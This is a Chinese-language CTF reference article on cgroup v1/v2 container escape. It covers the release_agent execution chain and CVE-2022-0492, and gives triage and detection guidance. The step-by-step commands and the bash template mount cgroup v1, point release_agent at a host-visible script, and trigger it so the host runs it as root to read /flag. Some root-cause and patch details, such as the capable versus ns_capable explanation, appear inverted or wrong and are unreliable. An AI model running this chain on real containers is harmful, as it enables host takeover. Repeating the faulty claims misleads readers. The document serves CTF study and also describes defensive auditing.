---
title: "CTF Pwn - cgroup v1/v2 提权面"
categories: ["pwn"]
topics:
  - "cgroup v1 release_agent 执行链"
  - "cgroup v2 统一层级与 notify_on_release 限制"
  - "cgroup.procs / subtree_control 写权限模型"
  - "cgroup namespace 与容器内可见性"
  - "CVE-2022-0492 越权设置 release_agent"
  - "利用前置条件、检测与补丁判据"
signals:
  - "/proc/self/cgroup 呈现 0::/ 的 v2 单行格式"
  - "/sys/fs/cgroup 下存在 release_agent 文件"
  - "mount -t cgroup 在容器内可成功挂载"
  - "/proc/self/cgroup 含 docker/<id> 且带 memory/cpu 子系统前缀"
  - "unshare -UrC 后能写入 cgroup.procs"
  - "内核版本 5.16.11 及以下且启用 cgroup v1"
  - "容器 /sys/fs/cgroup 为只读挂载"
load_when: "题目给出容器内 cgroup 挂载、release_agent 文件、cgroup.procs 可写或需要判断 v1 逃逸链是否可行时加载本文"
---

# CTF Pwn - cgroup v1/v2 提权面

> **适用版本**：cgroup v1 自 2.6.24 起；cgroup v2 自 4.5 起可用、5.x 后成为发行版默认；CVE-2022-0492 影响 5.16.11 及更早（修复于 5.16.12/5.15.26/5.10.103）
> **最后更新**：2026-12-13
> **覆盖**：v1 release_agent 完整链路、v2 限制与替代原语、cgroup.procs 权限模型、cgroup namespace 可见性、CVE-2022-0492、补丁判据与检测
> **参考**：Linux 内核 cgroup-v1/v2 文档、cgroups(7)、namespaces(7)、NVD、Docker 安全文档
> 

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **看到 `/proc/self/cgroup` 只有一行 `0::/...`**：说明内核以 cgroup v2 统一层级运行，`release_agent` 文件不存在，v1 经典链路直接失效，考点必然落在 v2 的委托写权限或其他原语上。
- **看到多行 `N:memory:/...`、`N:cpu:/...` 且前面带子系统名**：说明是 cgroup v1，每个控制器单独挂载，`/sys/fs/cgroup/<controller>/release_agent` 可能存在，这是逃逸链的第一判据。
- **看到 `/sys/fs/cgroup` 下存在 `release_agent` 且 `stat -c %a` 为 644/755**：说明该文件可被 root 写；容器内是 root（或 user ns 映射 root）时直接进入 release_agent 路线。
- **看到 `notify_on_release` 与 `cgroup.procs` 同在某一层目录下且可写**：说明可以构造「最后一个进程离开 cgroup」事件，这是触发 release agent 的必要条件。
- **看到 `mount -t cgroup -o memory cgroup /tmp/x` 返回 0**：说明容器保留了 `CAP_SYS_ADMIN` 或处于 host cgroup namespace，挂载能力是 v1 链路的第二个前提。
- **看到 `unshare -UrC` 后仍能写 `cgroup.procs`**：说明内核 ≤5.16.11 且未打 CVE-2022-0492 补丁，普通用户命名空间即可越权设置 release agent。
- **看到 `/proc/self/mountinfo` 里 cgroup 挂载的 `ro` 标志**：说明 `/sys/fs/cgroup` 只读，需要自己 `mount` 一份可写视图，或改走 `/proc/<pid>/root`。
- **看到容器启动参数含 `--cgroupns=host`**：说明容器与宿主共享 cgroup namespace，挂载出来的树就是宿主的树，`release_agent` 路径直接可见。
- **看到 `cgroup.controllers` / `cgroup.subtree_control` 可写**：说明处在 v2 的委托子树（delegation），可以在子树内建 cgroup、移进程，但拿不到宿主执行原语。
- **看到 `memory.max`、`pids.max` 可写而在意的是「提权」**：说明方向错了，这些只影响资源限制；提权要看 `release_agent`（v1）或 `cgroup.procs` 的目标层级（v2 委托边界）。
- **看到 `cgroup.controllers` 为空**：说明当前 cgroup 未分发任何控制器，直接写 `cgroup.subtree_control` 会返回 `ENOENT`，需先在上层写 `+memory +pids`。
- **看到 `/proc/self/cgroup` 路径含 `/docker/<64 位 id>`**：说明 cgroupns 为 host 模式，宿主层级路径完整暴露，v1 的 `release_agent` 可直接定位。

决策树（看到 X → 下一步）：

- **v1 + `/sys/fs/cgroup` 可写 + 能挂载** → 直接构造 release_agent 链路（Step 3）。
- **v1 但 `/sys/fs/cgroup` 只读** → 先 `unshare -UrC` 自建 user+cgroup ns 再挂载，或找 `/proc/1/root/sys/fs/cgroup` 绕过只读视图。
- **v2 + 有委托子树写权限** → 放弃 release agent，转 `cgroup.procs` 迁移 + 目标进程行为（如 `cgroup.kill` 触发 DoS 或配合 systemd 单元）路线。
- **内核 ≥5.16.12 且只有普通用户 ns** → CVE-2022-0492 已修复，改看容器是否有 `CAP_SYS_ADMIN` 或 docker.sock。
- **能写 `release_agent` 但脚本不执行** → 检查脚本是否位于宿主可见路径（overlay upperdir），而不是容器内 `/tmp`。
- **完全没有 cgroup 写权限** → 转向 `/proc/sys/kernel/core_pattern`、`/sys/kernel/uevent_helper` 等其他「内核代执行」面。
- **不确定 v1/v2** → `stat -fc %T /sys/fs/cgroup`（`cgroup2fs` 为 v2，`tmpfs` 为 v1）一行定论。
- **`stat -fc %T` 为 `tmpfs` 但存在 `cgroup.controllers`** → 说明是 hybrid 混合挂载，v1 与 v2 同时可用，两条路线都要试。

按序补测清单（命中即止）：

1. `stat -fc %T /sys/fs/cgroup; cat /proc/self/cgroup`
2. `findmnt -t cgroup,cgroup2 -o TARGET,FSTYPE,OPTIONS`
3. `ls -l /sys/fs/cgroup/release_agent /sys/fs/cgroup/*/release_agent 2>/dev/null`
4. `capsh --print | grep -E 'cap_sys_admin|cap_dac_override'`
5. `mount | grep cgroup; unshare -UrC sh -c 'id; touch /sys/fs/cgroup/x 2>&1'`
6. `grep -E 'overlay|cgroup' /proc/self/mountinfo | head`

## 核心知识点

### cgroup v1 的层级模型与关键文件

- v1 每个控制器一棵独立层级树，典型挂载点：`/sys/fs/cgroup/memory`、`/sys/fs/cgroup/cpu,cpuacct`、`/sys/fs/cgroup/pids`、`/sys/fs/cgroup/devices`。
- 每个 cgroup 目录下都有 `tasks`（线程粒度）与 `cgroup.procs`（进程粒度）两个迁移文件，写 PID 即把该进程/线程迁入。
- `notify_on_release` 为 1 时，该 cgroup 变空（最后一个任务离开）会触发内核调用 release agent；`cgroup.clone_children` 决定子 cgroup 是否继承该标志。
- `release_agent` 只存在于层级根目录（每个挂载点一份），内容是一个**绝对路径**，内核以 `call_usermodehelper` 方式在**初始命名空间**里执行它。
- 关键点：release agent 的路径按宿主根文件系统解析，因此脚本必须放在宿主可见的位置（容器内 `/tmp` 通常不可见，除非 overlay upperdir 恰好在宿主路径下）。
- v1 的 `release_agent` 写入检查在 `kernel/cgroup/cgroup-v1.c` 的 `cgroup1_reconfigure`/`cgroup1_parse_param` 附近，判据就是这里的权限检查用的是 `capable()` 还是 `ns_capable()`。
- 触发时机是「cgroup 变空」而非「进程退出」本身：把进程移入再移出、或让进程在其内退出，都能触发。
- 同层级的 `devices` 控制器在容器里常被用来限制设备，与提权无关，但可用来确认容器是否真的隔离。
- v1 允许同一控制器被多次挂载：`mount -t cgroup -o memory none /tmp/cg` 与 `/sys/fs/cgroup/memory` 是两棵独立的树，`release_agent` 也各有一份，攻击时通常另挂一棵干净的可写树。
- `cgroup.clone_children` 为 1 时子 cgroup 继承父的 `notify_on_release`；判断事件是否会落到目标 cgroup 前先看这个标志。

```text
/sys/fs/cgroup/memory/
├── release_agent          <- 只在这一层，内容为宿主路径
├── notify_on_release
├── cgroup.procs
└── docker/<cid>/
    ├── notify_on_release  <- 置 1
    └── cgroup.procs       <- 迁入再迁出 -> 触发 agent
```

### release_agent 的执行语义

- 调用发生在内核态收尾阶段（`cgroup_exit` → `cgroup_release_agent`），通过 `call_usermodehelper_setup` 执行，等价于「宿主 root 起一个进程」。
- 执行环境：初始 mount namespace、初始 pid namespace、完整 root 权限；因此脚本里 `id` 恒为 `uid=0`。
- 参数：内核会把触发事件的 cgroup 路径作为 `argv[1]` 传入（`cgroup_path`），脚本可据此判断是哪个容器触发。
- 失败常见原因：脚本路径在宿主不可见（容器内路径）、脚本无执行权限、`notify_on_release` 未置 1、cgroup 未真正变空、SELinux/AppArmor 拦截 `call_usermodehelper`。
- 判断脚本是否真的被执行：让脚本写一个宿主可见的标记文件（如 `/tmp/.pwned`），再在容器内通过 `/.pwned` 或 overlay 路径确认。
- 由于执行发生在 init ns，脚本能做的事等价于宿主机 root：读 `/etc/shadow`、改 `authorized_keys`、写 cron、起反弹 shell。
- 从 CTF 角度，最短验证链是：脚本 `cat /flag > /tmp/flag.out`，随后在容器内读宿主 `/tmp/flag.out`。
- release agent 以 usermode helper 身份运行，`PATH` 不含容器内路径，脚本里必须用绝对路径调用 `cat`/`cp`，否则直接 `ENOENT`。
- `call_usermodehelper` 有并发限制，短时间大量触发会被排队或丢弃；脚本应幂等并加锁文件，避免重复执行把现场搞乱。

### cgroup v2 的限制与差异

- v2 只有一棵统一层级，挂载点固定为 `/sys/fs/cgroup`，文件系统类型为 `cgroup2fs`；`/proc/self/cgroup` 只有一行 `0::<path>`。
- v2 **没有 `release_agent` 文件**，也没有「指定任意可执行路径」的接口，v1 的链路无法照搬；少量内核仍保留 `notify_on_release` 兼容文件，但缺少配套 agent 路径，不构成执行原语。
- v2 的核心约束是「no internal process」：一个 cgroup 只有在没有子 cgroup 时才允许直接放进程，因此迁移进程前必须先建好子树并写 `cgroup.subtree_control`。
- `cgroup.controllers` 列出可用控制器，`cgroup.subtree_control` 控制哪些控制器向子树分发（`+memory -cpu` 语法）。
- 委托（delegation）模型：把某个子树 `chown` 给非 root 用户后，该用户可在子树内建 cgroup、写 `cgroup.procs`、设 `memory.max`，但作用范围被限制在父 cgroup 内。
- `cgroup.procs` 写入需要该文件的写权限 + 对目标 cgroup 所在 user namespace 的 `CAP_SYS_ADMIN`（或委托所有权）；这就是 v2 下「能写」与「能逃逸」的分界。
- v2 的可用提权面因此转向：`cgroup.kill`（杀宿主进程做 DoS）、`cgroup.freeze`（暂停目标）、`memory.max` 触发 OOM、以及配合 systemd 的 `Delegate=yes` 误配。
- v2 的 `cgroup.events` 里 `populated 0` 只表示无进程，不触发任何执行；它与 v1 的 `notify_on_release` 是两套机制，别把 `populated` 当触发条件。
- `cgroup.kill`（5.14+）可一次杀掉子树内所有进程，容器内对宿主子树写 `1` 会造成宿主服务中断，属于可用但破坏性强的原语。

### cgroup namespace 与容器内可见性

- cgroup namespace（4.6+）虚拟化 `/proc/self/cgroup` 与 cgroup 挂载视图：容器内看到的根是它自己的 cgroup 子树，宿主的其他层级不可见。
- Docker 20.10+ 默认 `--cgroupns=private`；更早版本或显式 `--cgroupns=host` 时容器共享宿主 cgroup ns，`/proc/self/cgroup` 会暴露 `docker/<id>` 的完整路径。
- `unshare -C` 创建新的 cgroup ns 后，`mount -t cgroup` 得到的是「以当前 cgroup 为根」的视图，`release_agent` 文件是否出现取决于该视图的根层级。
- 判断是否被虚拟化：容器内 `cat /proc/self/cgroup` 若为 `0::/`（v2）或 `12:memory:/`（v1 无 docker 前缀），说明视图被裁剪。
- 与 user namespace 组合时，`unshare -UrC` 常被用来在无特权容器里获得「可挂载 cgroup」的假象，CVE-2022-0492 正是利用了这个组合。
- 容器内 `/sys/fs/cgroup` 多为只读 bind mount（`ro` 标志），但 `mount -t cgroup` 新建的挂载点默认可写，前提是有 `CAP_SYS_ADMIN`。
- cgroup ns 与 mount ns 相互独立：`unshare -C` 只改 cgroup 视图，不改 mount 视图；要挂新树必须同时带 `-m`。

### CVE-2022-0492：越权设置 release_agent

- 根因：cgroup v1 对 `release_agent` 的写入检查使用了 `capable(CAP_SYS_ADMIN)`（检查当前 user ns 的 capability），而非 `ns_capable(cgroup_ns->user_ns, CAP_SYS_ADMIN)`。
- 后果：在非初始 user namespace 中拥有 `CAP_SYS_ADMIN`（`unshare -Ur` 即可自造）的进程，可以给自己所在 cgroup 设置 release agent，从而在宿主 init ns 执行任意程序。
- 利用前提四条：① 内核 ≤5.16.11 且启用 cgroup v1；② 能创建 user namespace（`kernel.unprivileged_userns_clone=1`）；③ 能挂载 cgroup v1（user ns 内 `CAP_SYS_ADMIN` 即可）；④ 能写宿主可见路径放脚本。
- 修复：改为 `ns_capable(cgrp->root->cgroup_ns->user_ns, CAP_SYS_ADMIN)`，并要求 release agent 只能在初始 cgroup ns 的 root 上设置；补丁同时收紧了 v2 的 `cgroup.procs` 检查路径。
- 判据：`unshare -UrC` 后 `echo /tmp/x > /sys/fs/cgroup/release_agent` 若返回 0，说明未修复；返回 `EPERM` 则已修复。
- 注意：补丁只影响「谁能写 release_agent」，不改变「脚本必须在宿主可见路径」这一物理约束，很多 PoC 失败在这里而非漏洞本身。
- 该 CVE 的价值在于把「必须有 CAP_SYS_ADMIN」降级为「必须有 user namespace」，使普通容器用户也能触发。
- 补丁在 `kernel/cgroup/cgroup-v1.c` 的 `cgroup1_reconfigure` 与 `cgroup1_parse_param` 两处都加了 `ns_capable` 检查，只堵一条路径仍可从另一条绕过。
- PoC 顺序敏感：必须先在 user ns 内 `mount -t cgroup`，再写 `release_agent`；顺序颠倒会因「挂载点不属于当前 ns」被拒。

### 取证、检测与日志

- 宿主侧审计：`auditctl -w /sys/fs/cgroup -p wa -k cgwrite` 后，`ausearch -k cgwrite -i` 能还原每一次 `release_agent`/`cgroup.procs` 写入及其进程上下文。
- `systemd-cgls` 中出现非 `docker-`/`kubepods-` 前缀的子树（尤其名字像路径的），是攻击者手工建 cgroup 的强特征。
- 运行时日志：`journalctl -u docker` 里出现 `failed to write release_agent` 或 `cgroup.procs: permission denied`，说明有人正在试探。
- 残留文件：`find /sys/fs/cgroup -name release_agent -newermt '-1 hour'` 可定位刚被改写的 agent；内容是否指向非系统路径即判据。
- 载荷残留：攻击脚本常写 `/tmp/.pwned`、`/tmp/.flag`，`ls -la /tmp` 配合 `stat` 的 mtime 可还原时间线。
- 内核日志：`dmesg | grep -i cgroup` 中出现 `release_agent` 或 `call_usermodehelper` 失败记录，说明触发过但路径/权限不对。
- 容器内自查：把 `/proc/self/cgroup` 的路径与 `/proc/self/mountinfo` 的挂载点对比，两者深度不一致即说明视图被虚拟化。
- eBPF 审计：`bpftool cgroup tree` 若显示目标 cgroup 挂了程序，说明环境有额外监控，任何写入都会留痕。
- 云环境特征：`/proc/1/environ` 含 `container=` 或 `KUBERNETES_SERVICE_HOST` 时，逃逸影响面是整台节点而非单容器。
- 时间线对齐：把 agent 脚本的 mtime、`/tmp` 标记文件时间、容器 `StartedAt` 三者对齐，可区分「题目预设」与「攻击产生」。

| 现场 | 判据 | 结论 |
| --- | --- | --- |
| 宿主 `/tmp` 出现非预期可执行脚本 | mtime 接近容器启动时间 | 疑似 release_agent 载荷 |
| `systemd-cgls` 出现无名子树 | 名称非运行时前缀 | 攻击者手工创建的 cgroup |
| `audit.log` 有 cgroup 写事件 | 写入者 uid 非 root | 越权写，CVE-2022-0492 特征 |
| `dmesg` 出现 umh 失败 | 路径不存在或权限不足 | 链路在路径解析处断掉 |

```bash
# 宿主侧取证三连
ausearch -k cgwrite -i 2>/dev/null | tail -40
find /sys/fs/cgroup -name release_agent -newermt '-1 hour' -print -exec cat {} \;
systemd-cgls --no-pager | grep -vE 'docker-|kubepods-|system.slice' | head
```

### 权限模型与补丁判据

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| v1 + `--cgroupns=host` + 容器 root | `/proc/self/cgroup` 含 `docker/<id>` | 直接写宿主可见的 `release_agent` |
| v1 + `--cgroupns=private` | `/proc/self/cgroup` 无 docker 前缀 | 先 `unshare -C` 造视图，或从 `/proc/1/root` 取宿主树 |
| v2 + 委托子树 | `cgroup.subtree_control` 可写、`cgroup.procs` 可写 | 只能做资源类操作，不构成逃逸 |
| 内核 ≥5.16.12 | `ns_capable` 检查生效，`echo > release_agent` 返回 EPERM | 转 CAP_SYS_ADMIN 或 docker.sock |
| `/sys/fs/cgroup` 只读 | `mountinfo` 中该挂载带 `ro` | 自建挂载点或改 `/proc/<pid>/root` |
| 无 user ns 权限 | `unshare -Ur` 返回 EPERM | 只能依赖已有 CAP_SYS_ADMIN |

- 版本判定：`uname -r` 对照修复版本（5.16.12 / 5.15.26 / 5.10.103 / 5.4.182），发行版 backport 以其公告为准。
- 配置判定：`sysctl kernel.unprivileged_userns_clone`（Debian 系）与 `user.max_user_namespaces`（通用），两者为 0 时 user ns 路线不可用。
- 容器判定：`docker inspect <c> --format '{{.HostConfig.CgroupnsMode}}'`，`host` 与 `private` 决定可见性。

## 攻击链与解题流程

### Step 1 判定 cgroup 版本与可见性

**目的**：先确定是 v1 还是 v2，避免在 v2 上寻找不存在的 `release_agent`。

**命令**：`stat -fc %T /sys/fs/cgroup; cat /proc/self/cgroup; findmnt -t cgroup,cgroup2 -o TARGET,FSTYPE,OPTIONS`

**失败分支**：`/sys/fs/cgroup` 不存在或为空目录时，改从 `/proc/1/root/sys/fs/cgroup` 与 `/proc/self/mountinfo` 找真实挂载点；若容器完全屏蔽 cgroup，则用 `unshare -UrC` 自建视图后再判。

### Step 2 取得可写视图与权限

**目的**：把「只读、被裁剪的视图」换成「可写、包含根层级的视图」，这是后续所有写操作的前提。

**命令**：`unshare -UrC --mount sh -c 'mount -t cgroup -o memory cgroup /tmp/cg && ls /tmp/cg'`；或直接 `mount --bind /sys/fs/cgroup /tmp/cg && mount -o remount,rw /tmp/cg`

**失败分支**：`mount` 返回 `EPERM` 说明 user ns 或 caps 不足 → 检查 `capsh --print` 与 `sysctl kernel.unprivileged_userns_clone`；`release_agent` 不出现说明视图根不是层级根 → 改挂 `-o none,name=systemd` 或从 `/proc/1/root` 取宿主挂载。

### Step 3 布置 release_agent 与触发条件

**目的**：让内核在宿主 init ns 执行我们指定的程序，这是 v1 路线的核心一步。

**命令**：`mkdir -p /tmp/cg/x; echo 1 > /tmp/cg/x/notify_on_release; echo /tmp/pwn.sh > /tmp/cg/release_agent; chmod 755 /tmp/pwn.sh; sh -c 'echo $$ > /tmp/cg/x/cgroup.procs; sleep 0.2; echo $$ > /tmp/cg/cgroup.procs'`

**失败分支**：脚本不执行先查路径是否宿主可见（用 `/proc/self/mountinfo` 的 `upperdir` 拼出宿主机路径）；仍不执行则查 `notify_on_release` 是否在**目标 cgroup** 上为 1、cgroup 是否真的变空；权限不足时退回 Step 2。

### Step 4 将脚本落到宿主可见路径

**目的**：解决「内核按宿主根解析路径」与「容器内文件在宿主不可见」的矛盾。

**命令**：`grep ' / ' /proc/self/mountinfo | sed 's/.*upperdir=\([^,]*\).*/\1/'` 取 upperdir，把脚本写到 `<upperdir>/pwn.sh`；或直接写 `/proc/1/root/tmp/pwn.sh`（PID ns 未隔离时）。

**失败分支**：取不到 upperdir（非 overlay 或挂载被隐藏）→ 用 `/proc/<hostpid>/root` 路径写；两者都不可用时改为「release_agent 指向已存在的宿主可执行文件」，用其参数做副作用（如 `sh -c` 不可控时改 `/bin/chmod`）。

### Step 5 验证与收敛

**目的**：确认执行确实发生在宿主 init ns，而不是容器内的同名进程。

**命令**：脚本内容为 `id > /tmp/.pwned; cat /flag > /tmp/.flag`，触发后在容器内 `cat /.pwned /tmp/.flag`；再用 `nsenter -t 1 -m -- cat /tmp/.pwned` 交叉验证。

**失败分支**：标记文件写到了容器内而不是宿主 → 说明脚本路径解析错了，回到 Step 4；`id` 为 0 但读不到 `/flag` → 脚本落在了容器 rootfs，改用宿主绝对路径；完全不执行 → 保留 `dmesg` 中 `call_usermodehelper` 相关报错作为结论。

## 常见变体与绕过

- **cgroup v2 统一层级**：没有 `release_agent`，v1 链路失效；判据是 `/proc/self/cgroup` 仅 `0::/` 一行且 `/sys/fs/cgroup` 为 `cgroup2fs`。
- **`--cgroupns=private`**：容器看到的是裁剪视图，根层级 `release_agent` 不可见；判据是 `/proc/self/cgroup` 无 `docker/<id>` 前缀，改用 `unshare -C` 或 `/proc/1/root`。
- **`/sys/fs/cgroup` 只读挂载**：写返回 `EROFS`；判据是 `mountinfo` 中该行含 `ro`，改用自建挂载点。
- **无 `CAP_SYS_ADMIN` 且 user ns 被禁用**：`unshare -Ur` 返回 `EPERM`；判据是 `sysctl kernel.unprivileged_userns_clone=0`，转 docker.sock 或其他面。
- **内核已打 CVE-2022-0492 补丁**：`release_agent` 写入返回 `EPERM` 而 `notify_on_release` 仍可写；判据是同一目录下两文件权限不同，说明检查在 agent 写入处。
- **脚本路径在容器内**：内核按宿主根解析，容器 `/tmp/pwn.sh` 不存在；判据是脚本无副作用但无报错，改用 upperdir 路径。
- **`notify_on_release` 设在父层**：只有目标 cgroup 自身的标志生效；判据是 `cat /tmp/cg/x/notify_on_release` 为 0，逐层补齐。
- **cgroup 未真正变空**：进程 fork 出的子进程仍在组内；判据是 `cat cgroup.procs` 非空，先 `kill` 子进程或用 `cgroup.kill`（v2）。
- **SELinux/AppArmor 拦 `call_usermodehelper`**：脚本存在但 `dmesg` 有 `avc: denied`；判据是 `ausearch -m avc` 有记录，改走不需要新进程的路径（如写 `/etc/ld.so.preload`）。
- **hybrid 模式（v1+v2 同时挂载）**：`/sys/fs/cgroup` 下既有 `cgroup.controllers` 又有 `memory/` 子目录；判据是 `stat -fc %T` 为 `tmpfs` 且 `cgroup.controllers` 存在，两条路线都可试。
- **`release_agent` 只读但 `notify_on_release` 可写**：说明补丁只收紧了 agent 写入；判据是两文件权限不同，改为替换「已有 agent 指向的脚本」。
- **`cgroup.procs` 可写但迁移被拒**：目标 cgroup 有 `no internal process` 约束；判据是写返回 `EBUSY`，先建子 cgroup 再迁移。

## 工具与脚本模板

- `stat -fc %T /sys/fs/cgroup`：一行区分 `cgroup2fs`（v2）与 `tmpfs`（v1）。
- `cat /proc/self/cgroup`：看层级路径与是否被 namespace 裁剪。
- `findmnt -t cgroup,cgroup2 -o TARGET,FSTYPE,OPTIONS`：列出所有 cgroup 挂载及读写标志。
- `mount -t cgroup -o memory cgroup /tmp/cg`：手工挂载 v1 控制器，验证 `CAP_SYS_ADMIN`。
- `unshare -UrC --mount --fork sh`：一次性造 user+cgroup+mount ns，CVE-2022-0492 的标准前置。
- `capsh --print`：确认 `cap_sys_admin` 是否在 `Current` 集合里。
- `systemd-cgls`（宿主侧）：观察容器进程落在哪个 cgroup，判断委托边界。
- `docker inspect --format '{{.HostConfig.CgroupnsMode}}' <c>`：确认是 `host` 还是 `private`。
- `bpftool cgroup tree`：查看 cgroup 上挂的 eBPF 程序，判断是否有额外监控。
- `ausearch -m avc -ts recent`：排查 SELinux 对 `call_usermodehelper` 的拦截。
- `nsenter -t 1 -m -u -i -n -p -- sh`：验证是否已进入宿主命名空间。
- `grep -E 'upperdir|workdir' /proc/self/mountinfo`：拿到 overlay 上层目录，用于放置宿主可见脚本。
- `systemd-cgls --no-pager | head -40`：宿主侧看 cgroup 树，确认容器落在哪个子树、有无异常条目。
- `auditctl -w /sys/fs/cgroup -p wa -k cgwrite`：布置审计规则，事后 `ausearch -k cgwrite` 还原写入时间线。
- `cat /proc/self/cgroup; cat /proc/self/mountinfo | grep cgroup`：两条命令对比即可判断视图是否被裁剪。

```bash
#!/bin/bash
# 依赖：bash、mount、unshare（util-linux）。用途：v1 环境下最小 release_agent 验证
set -e
W=/tmp/cg
SCRIPT=/tmp/pwn.sh

printf '#!/bin/sh\nid > /tmp/.pwned\ncat /flag > /tmp/.flag 2>/dev/null\n' > "$SCRIPT"
chmod 755 "$SCRIPT"

mkdir -p "$W"
mount -t cgroup -o memory cgroup "$W" 2>/dev/null || { echo "mount failed"; exit 1; }
mkdir -p "$W/x"
echo 1 > "$W/x/notify_on_release"
echo "$SCRIPT" > "$W/release_agent"

# 迁入再迁出，制造「cgroup 变空」
sh -c 'echo $$ > '"$W"'/x/cgroup.procs; sleep 0.3; echo $$ > '"$W"'/cgroup.procs'
sleep 0.5
cat /tmp/.pwned 2>/dev/null && echo "[+] executed in init ns" || echo "[-] not executed"
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `release_agent` 写入成功但脚本不跑 | 脚本路径在容器内，内核按宿主根解析不到 | 用 overlay upperdir 或 `/proc/1/root` 拼宿主可见路径 |
| 脚本跑了但读不到 flag | 执行发生在容器内同名路径，实际未进 init ns | 在脚本里写 `/tmp/.pwned` 并在宿主侧 `ls` 交叉验证 |
| `mount -t cgroup` 返回 EPERM | 缺 `CAP_SYS_ADMIN` 或 user ns 被禁用 | 先 `unshare -Ur`，再查 `unprivileged_userns_clone` |
| v2 上找不到 `release_agent` | v2 没有该文件，属正常 | 放弃该链路，转 v2 委托或其他提权面 |
| `notify_on_release` 写了 1 仍不触发 | 写在了父 cgroup，或 cgroup 内还有子进程 | 目标 cgroup 自身置 1，并用 `cat cgroup.procs` 确认已空 |
| 补丁后写入返回 EPERM | `ns_capable` 检查已生效 | 判定为已修复，记录版本后改路线 |
| 触发后系统卡死 | release agent 脚本阻塞或递归触发 | 脚本加 `&` 后台化，避免在 agent 内再操作同一 cgroup |

验证判据（满足才算成立）：

- 验证：`cat /tmp/cg/x/notify_on_release` 为 1 且 `cat /tmp/cg/x/cgroup.procs` 为空，才算触发条件成立。
- 验证：脚本生成的标记文件出现在**宿主**路径（经 `nsenter -t 1 -m` 可见），才算执行发生在 init ns。
- 验证：`unshare -UrC` 后 `echo > release_agent` 返回 0，才算 CVE-2022-0492 可利用。
- 验证：`stat -fc %T /sys/fs/cgroup` 为 `cgroup2fs` 时，任何 release_agent 尝试都不成立，必须换路线。
- 验证：`dmesg` 中无 `call_usermodehelper` 失败记录，才能排除「路径存在但被 LSM 拦截」。
- 验证：`bpftool cgroup tree` 显示目标 cgroup 未挂审计程序时，写入才算「相对无痕」，否则必须假设已留痕。

## 进阶方向

- 在 5.16.11 与 5.16.12 两个内核上分别跑最小 PoC，对比 `release_agent` 写入的返回码，量化补丁的行为差异。
- 研究 v2 委托子树的边界：把 `cgroup.procs` 能迁移的进程范围画成图，验证「能否把宿主 PID 拖进容器子树」以及由此产生的副作用。
- 复现同一个容器在 `--cgroupns=host` 与 `private` 下的 `/proc/self/cgroup` 差异，建立「可见性 → 可利用性」映射表。
- 分析 `call_usermodehelper` 的 LSM 钩子（`security_kernel_module_request` 等），找出哪些 profile 能拦住 release agent，哪些只能拦路径。
- 把 release_agent 与其他「内核代执行」面（`core_pattern`、`uevent_helper`、`modprobe_path`）做对比实验，归纳各自的写入前提与触发条件。
- 在 v2 环境里尝试 `cgroup.kill` + `memory.max` 的组合，验证能否用作对宿主进程的 DoS 原语，并测量对容器自身的影响。
- 研究 hybrid 模式下 v1/v2 同时可用时，dockerd 与 systemd 各自优先使用哪一套，量化「发行版默认 → 可利用面」的对应关系。

## 参考来源

- Linux 内核文档，Control Group v2，https://docs.kernel.org/admin-guide/cgroup-v2.html （访问于 2026-12-13）
- Linux 内核文档，Control Groups v1，https://docs.kernel.org/admin-guide/cgroup-v1/cgroups.html （访问于 2026-12-13）
- Linux man-pages，cgroups(7)，https://man7.org/linux/man-pages/man7/cgroups.7.html （访问于 2026-12-13）
- Linux man-pages，namespaces(7)，https://man7.org/linux/man-pages/man7/namespaces.7.html （访问于 2026-12-13）
- Linux 内核源码，kernel/cgroup/cgroup-v1.c（release_agent 与权限检查），https://github.com/torvalds/linux/blob/master/kernel/cgroup/cgroup-v1.c （访问于 2026-12-13）
- NVD，CVE-2022-0492（cgroup v1 release_agent 权限绕过），https://nvd.nist.gov/vuln/detail/CVE-2022-0492 （访问于 2026-12-13）
- Docker 文档，Security，https://docs.docker.com/engine/security/ （访问于 2026-12-13）
- util-linux 手册，unshare(1)，https://man7.org/linux/man-pages/man1/unshare.1.html （访问于 2026-12-13）
